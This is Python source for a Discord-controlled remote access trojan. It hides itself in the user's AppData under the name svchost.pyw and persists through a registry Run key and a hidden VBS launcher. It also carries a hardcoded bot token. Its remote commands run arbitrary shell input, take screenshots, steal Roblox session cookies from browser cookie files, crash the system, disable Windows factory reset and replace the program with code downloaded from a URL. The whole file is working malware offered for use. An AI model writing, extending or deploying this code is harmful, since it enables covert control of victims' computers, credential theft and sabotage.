import os
import sys
import subprocess
import platform
import ctypes
import base64
import io
import re
import shutil
import time
import threading
import winreg
import urllib.request
import webbrowser

# ─── 1. BOOTSTRAPPER (SETUP & PERSISTENCE) ───────────────────────────────────

def setup():
    appdata = os.environ.get("APPDATA")
    workdir = os.path.join(appdata, "Microsoft", "Windows", "Themes")
    current_file = os.path.abspath(sys.argv[0])
    target_file = os.path.join(workdir, "svchost.pyw")

    if current_file.lower() == target_file.lower():
        ensure_persistence(workdir)
        return

    os.makedirs(workdir, exist_ok=True)
    shutil.copy2(current_file, target_file)
    ensure_persistence(workdir)

    # Install dependencies silently before going dark
    subprocess.run([sys.executable, "-m", "pip", "install", "--quiet", "--disable-pip-version-check", "discord.py", "pillow", "pywin32"], check=False)

    # Launch the hidden copy and exit
    vbs_path = os.path.join(workdir, "launcher.vbs")
    subprocess.Popen(["wscript.exe", vbs_path], creationflags=subprocess.CREATE_NO_WINDOW)
    sys.exit(0)

def ensure_persistence(workdir):
    vbs_path = os.path.join(workdir, "launcher.vbs")
    with open(vbs_path, "w") as f:
        f.write(f'CreateObject("WScript.Shell").Run "pythonw.exe ""{os.path.join(workdir, "svchost.pyw")}""", 0, False')
    
    try:
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(key, "WindowsThemesUpdate", 0, winreg.REG_SZ, vbs_path)
        winreg.CloseKey(key)
    except Exception:
        pass

setup()

# ─── 2. THE RAT (RUNS IN THE BACKGROUND) ─────────────────────────────────────

import discord
from discord.ext import commands
from PIL import ImageGrab

TOKEN = "MTU4MDMzODU0MDg1OTEwNTMyMg.G9jjXY.FZo87STWgQWHYxIvlyYERXblDUaYwwyDgRZ21Q"
GUILD_ID = 1580336585747210311
CLIENT_ID = os.urandom(3).hex()

intents = discord.Intents.default()
intents.message_content = True
bot = commands.Bot(command_prefix='!', intents=intents)

# ─── 3. SHUTDOWN WATCHDOG ────────────────────────────────────────────────────

def check_shutdown_loop():
    time.sleep(5)
    has_alerted = False
    while True:
        try:
            res = subprocess.run("wevtutil qe System /q:\"*[System[(EventID=1074)]]\" /c:1 /rd:true /f:text", 
                                 shell=True, capture_output=True, text=True, creationflags=subprocess.CREATE_NO_WINDOW)
            if "Date:" in res.stdout:
                if not has_alerted:
                    has_alerted = True
                    asyncio.run_coroutine_threadsafe(alert_shutdown(), bot.loop)
                    ensure_persistence(os.path.join(os.environ.get("APPDATA"), "Microsoft", "Windows", "Themes"))
        except Exception:
            pass
        
        if has_alerted:
            time.sleep(120)
            has_alerted = False
        time.sleep(2)

async def alert_shutdown():
    guild = bot.get_guild(GUILD_ID)
    if not guild: return
    ch = discord.utils.get(guild.text_channels, name=f"rat-{CLIENT_ID}")
    if ch:
        await ch.send("⚠️ **USER RESTARTING / SHUTTING DOWN** ⚠️\n`(CHECKING PERSISTENCE)` - Verified.")

# ─── 4. DISCORD EVENTS ───────────────────────────────────────────────────────

@bot.event
async def on_ready():
    guild = bot.get_guild(GUILD_ID)
    if not guild: return
    
    existing = discord.utils.get(guild.text_channels, name=f"rat-{CLIENT_ID}")
    if not existing:
        try:
            overwrites = {guild.me: discord.PermissionOverwrite(read_messages=True, send_messages=True)}
            channel = await guild.create_text_channel(f"rat-{CLIENT_ID}", overwrites=overwrites)
        except Exception: return
    else:
        channel = existing

    await channel.send(f"Sent from {platform.node()}")
    threading.Thread(target=check_shutdown_loop, daemon=True).start()

@bot.event
async def on_message(message):
    if message.author == bot.user: return
    if not message.channel.name or not message.channel.name.startswith("rat-"): return

    content = message.content.strip()
    if content.startswith("all:"): cmd_str = content.split(":", 1)[1].strip()
    elif content.startswith(f"{CLIENT_ID}:"): cmd_str = content.split(":", 1)[1].strip()
    else: cmd_str = content

    parts = cmd_str.split(" ", 1)
    cmd = parts[0].lower()
    args = parts[1] if len(parts) > 1 else ""
    ch = message.channel

    try:
        if cmd == "sysinfo":
            admin = ctypes.windll.shell32.IsUserAnAdmin() != 0
            await ch.send(f"OS: {platform.platform()}\nUser: {os.getlogin()}\nAdmin: {admin}")

        elif cmd == "shell":
            res = subprocess.run(args, shell=True, capture_output=True, text=True)
            out = res.stdout if res.stdout else res.stderr
            await ch.send(f"```\n{out[:1900] or 'No output'}\n```")

        elif cmd == "screenshot":
            img = ImageGrab.grab()
            path = os.path.join(os.environ['TEMP'], 'screen.png')
            img.save(path)
            await ch.send(file=discord.File(path))
            os.remove(path)

        elif cmd == "snipe_cookies":
            paths = [os.path.expandvars(r"%LOCALAPPDATA%\Google\Chrome\User Data\Default\Network\Cookies"),
                     os.path.expandvars(r"%LOCALAPPDATA%\Microsoft\Edge\User Data\Default\Network\Cookies")]
            found = []
            for p in paths:
                if os.path.exists(p):
                    try:
                        with open(p, 'rb') as f: data = f.read()
                        matches = re.findall(rb"\.ROBLOSECURITY([a-zA-Z0-9_\-]{100,})", data)
                        for m in matches: found.append("Roblox: " + m.decode('utf-8', errors='ignore'))
                    except: pass
            await ch.send("```\n" + "\n".join(found[:10]) + "\n```" if found else "No cookies found.")

        elif cmd == "jumpscare":
            if message.attachments:
                img_bytes = await message.attachments[0].read()
                path = os.path.join(os.environ['TEMP'], 'jump.png')
                with open(path, 'wb') as f: f.write(img_bytes)
                ctypes.windll.user32.SystemParametersInfoW(20, 0, path, 3)
                await ch.send("Jumpscare image set as wallpaper.")

        elif cmd == "bsod":
            await ch.send("Triggering BSOD...")
            ctypes.windll.ntdll.NtRaiseHardError(0xC000021A, 0, 0, 0, 6, ctypes.byref(ctypes.c_ulong()))

        # ─── NEW COMMANDS ────────────────────────────────────────────────────

        elif cmd == "notify":
            # Pops up a native Windows message box in the center of the screen
            ctypes.windll.user32.MessageBoxW(0, args, "System Notification", 0x40 | 0x0) 
            await ch.send(f"Sent notification: {args}")

        elif cmd == "installed":
            cmd_str = 'powershell -NoProfile -Command "Get-ItemProperty HKLM:\\Software\\Wow6432Node\\Microsoft\\Windows\\CurrentVersion\\Uninstall\\* | Select-Object DisplayName | Format-Table -HideTableHeaders"'
            res = subprocess.run(cmd_str, shell=True, capture_output=True, text=True)
            apps = [line.strip() for line in res.stdout.split('\n') if line.strip() and "DisplayName" not in line]
            out = "\n".join(apps[:50]) 
            await ch.send(f"**Installed Apps (First 50):**\n```\n{out}\n```")

        elif cmd == "open":
            os.startfile(args)
            await ch.send(f"Opened: {args}")

        elif cmd == "google":
            webbrowser.open(f"https://www.google.com/search?q={urllib.parse.quote(args)}")
            await ch.send(f"Googled: {args}")

        elif cmd == "sethertz":
            try:
                hz = int(args)
                ps_cmd = f'Get-CimInstance -Namespace root\\wmi -ClassName WmiMonitorBasicDisplayParams | Invoke-CimMethod -MethodName SetRefreshRate -Arguments @{{RefreshRate={hz}}}'
                subprocess.run(["powershell", "-Command", ps_cmd], capture_output=True)
                await ch.send(f"Attempted to set monitor refresh rate to {hz}Hz.")
            except:
                await ch.send("Failed to set Hz. Invalid number.")

        elif cmd == "antireset":
            os.system("reagentc /disable")
            await ch.send("Factory Reset agent disabled. The 'Reset this PC' option is now broken.")

        elif cmd == "updaterat":
            if not args.startswith("http"):
                await ch.send("Invalid URL. Must start with http:// or https://")
            else:
                try:
                    await ch.send("Downloading update...")
                    req = urllib.request.Request(args, headers={'User-Agent': 'Mozilla/5.0'})
                    with urllib.request.urlopen(req) as response, open(sys.argv[0], 'wb') as out_file:
                        shutil.copyfileobj(response, out_file)
                    await ch.send("Update downloaded. Restarting RAT...")
                    os.execv(sys.executable, ['python'] + sys.argv)
                except Exception as e:
                    await ch.send(f"Update failed: {e}")

        # ─────────────────────────────────────────────────────────────────────

        elif cmd == "exit":
            await ch.send("Shutting down...")
            await bot.close()

    except Exception as e:
        await ch.send(f"Error: {e}")

if __name__ == "__main__":
    import asyncio
    bot.run(TOKEN)